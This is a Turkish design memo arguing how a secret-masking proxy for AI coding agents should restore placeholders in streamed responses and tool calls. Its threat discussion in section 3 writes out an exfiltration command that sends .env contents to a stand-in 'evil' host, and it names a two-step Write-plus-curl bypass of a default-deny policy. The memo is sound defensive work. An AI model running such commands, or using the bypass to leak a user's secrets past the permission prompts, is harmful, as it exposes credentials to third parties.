# R04 — advocate: RESPONSE-SIDE RESTORE

## 1. Streaming restore — tek algoritma, zamanlayıcı yok
Kanal = content-block index veya tool-call index. Kanal başına <= `MAX` byte'lık kuyruk (`MAX` = derleme sabiti, en uzun placeholder biçimi; 10 char id ile <= 32).
1. Delta kuyruğa eklenir. Tam `[[...]]` bulunursa vault'a **exact** bakılır: varsa değer yazılır (plain kanalda ham, JSON-fragment kanalında JSON-string-escape edilmiş), yoksa aynen bırakılır.
2. Tutulan kısım = kapanmamış son `[[`'den itibaren, ya da sondaki tek `[`. Kapanış `MAX` byte içinde gelmezse aynen bırakılır. Gerisi hemen gönderilir.
3. Tüm metni tutulan delta'nın event'i **hiç gönderilmez** (data'sız frame yok; PasteGuard #203, 04 §3). `content_block_stop` / `.done` / stream sonunda kuyruk aynen boşaltılır. `ping` ve reasoning kanalları kuyruğa girmez.
4. Responses `.done` / `response.completed` tam metin tekrarlarında aynı ikame (04 §2.3).
- **TTFT:** `[` içermeyen stream'de ek gecikme 0; en kötü durumda <= 32 byte bir sonraki delta'ya kadar bekler. Hedef: TTFT delta <= 1 ms (perf R1). Timer yok, idle wakeup 0 kalır.
- **Bozulmuş placeholder** (`[EMAIL_a1b2]`, çevrilmiş, uydurulmuş id): **fuzzy restore asla** (06 §2.3). Aynen geçer, sayılır. Fuzzy eşleşme forgery yüzeyini geri açar ve yanlış değeri dosyaya yazar.
- **JSON-arg kanalı:** placeholder alfabesi escape gerektirmediği için aynı tarayıcı ham fragment üstünde çalışır; yalnız yazılan değer escape edilir (PEM `\n`, parolada `"`). Derinlik-2 (string içinde JSON) durumunda escape sayısını proto belirlesin; kuralı basit tutmak için önerim: escape gerektiren karakter içeren değer derinlik-2'de restore edilmez, sayılır.

## 2. Kimsenin konuşmadığı DX hatası: canlı stderr uyarısı
sec R1 md.6 "placeholder kalır + stderr uyarısı", perf R3 "stderr ilerleme satırı" diyor. Wrapper modunda terminal child'ın tam ekran TUI'sine ait; proxy'nin stderr'e yazdığı her satır Claude Code ekranını bozar ya da hiç görünmez. **Kural: child çalışırken proxy tty'ye 0 byte yazar.** Her şey çıkış özetine ve `--log <dosya>`'ya (değersiz) gider. Sonucu: restore edilmeyen bir secret'ı kullanıcı canlı öğrenemez; yalnız ajanın 401 alıp bocaladığını görür. Tool politikası bu gerçekle tartılmalı.

## 3. Tool-call restore politikası — sec'e kısmi teslim, shell'de direniyorum
İki tarafın da abarttığını kabul ediyorum:
- Benim R1 gerekçem zayıftı: `.env`'de `API_KEY=[[SECRET_x]]` gören model çoğunlukla `curl -H "Authorization: Bearer $API_KEY"` yazar; literal gerekmez.
- sec'in gerekçesi de zayıf: gerçek saldırı `curl evil/?k=$(cat .env)` biçimindedir; secret proxy'den **hiç geçmez**, restore politikası onu durdurmaz. Default-deny yalnız modelin literal placeholder yazdığı tek adımlı varyantı keser; sec'in kendi yazdığı iki adımlı bypass (`Write` + `curl -d @file`) açık kalır.
Öneri — tip x sink, 3 satır, heuristic yok:
| Sink (binary'de kapalı isim tablosu, ~15 isim) | PII | Secret |
|---|---|---|
| Assistant text, file tool'ları (`Edit/Write/MultiEdit/NotebookEdit/apply_patch`) | restore | restore |
| Shell (`Bash`, `shell`, `local_shell`, `exec_command` ...) | restore | **restore** |
| Diğer her şey: `WebFetch` türü, tüm MCP, **bilinmeyen tool** | restore | **restore yok** (teslim) |
- **Teslim gerekçesi:** network/MCP argümanı üçüncü tarafa gider; orada literal secret'ın meşru kullanımı yok denecek kadar az, kırılma maliyeti ~0.
- **Shell'de direnme gerekçesi:** restore yoksa `echo "KEY=[[SECRET_x]]" >> .env` ve `sed -i` kullanıcının dosyasına sessizce çöp yazar; §2 yüzünden canlı uyarı da yok. Restore varsa tek adımlı exfil, gerçek anahtarı ve hedef host'u gösteren permission prompt'unda kullanıcıya **görünür**. Görünür risk, sessiz dosya bozulmasından iyidir. Shell içi `curl/nc` kelime avı (06 §2.6) yok: atlatılır ve `Authorization` header'lı meşru çağrıyı keser.
- **Tartışmayı ölçüm bitirsin:** 20 görevlik sabit set (06 §4.3 task utility), içinde 5 "`.env`'deki anahtarla API çağır / config yaz" görevi; iki politika da koşulur. Shell-deny başarıyı <= 2 puan düşürüyorsa sec'in default'unu kabul ederim. Tek anahtar: `--secret-restore=files|files+shell|all`.

## 4. Disk ve restart — sec'in yanındayım, proto'nun kalıcı journal'ına itiraz
proto R3 §B2: oturum-id'li `0600` dosyada key + append-only journal, TTL 30 gün. Gerekçeleri (20 sn donma, model güncellenince span değişimi) doğru ama bedeli küçük, tek seferlik:
- `--resume`'da yeni key ile: user/tool leaf'leri yeniden taranır, client'taki assistant text zaten restore edilmiş gerçek değer taşıdığı için yeni id ile maskelenir. Kayıp = bir turluk cache miss (cache TTL 5 dk / 1 sa; çoğu resume zaten TTL dışında) + thinking'in bir kez düşmesi (Claude Code kendi toparlar [V], 04 §4.3).
- Eski id'ler yalnız düşen thinking'de ve restore edilmemiş yerlerde kalır; model onları yeniden yazarsa "unrestored" sayacına düşer. Kabul edilebilir, README'ye bir cümle.
- 20 sn donma yalnız model tier açıkken ve yalnız user prose + prefilter'lı pencereler için; 1 MB'ın tamamı için değil.
- Kalıcı journal'ın maliyeti kod: dosya biçimi, TTL temizliği, eşzamanlı process kilidi, bozuk dosya yolu, session-id eşlemesi. v0.1 için YAGNI.
**Sıra:** v0.1 = diskte 0 byte (vault, key, span cache RAM). Resume maliyeti ölçülür. Rahatsız ediyorsa önce **yalnız key** (32 byte, `0600`, opt-in): tier 0 saf fonksiyon olduğundan placeholder'ların çoğu aynı çıkar; journal ancak o da yetmezse.

KARAR ÖNERİSİ:
1. Restore = kanal başına <= 32 byte hold-back, exact match, fuzzy yok, timer yok; child çalışırken tty'ye 0 byte, her şey çıkış özetinde.
2. Secret restore default `files+shell`; network/MCP/bilinmeyen tool'da restore yok; shell kararı 20 görevlik utility ölçümüyle kesinleşir. PII her yere.
3. v0.1'de diskte hiçbir şey yok; kalıcılık ölçüm isterse önce yalnız key.
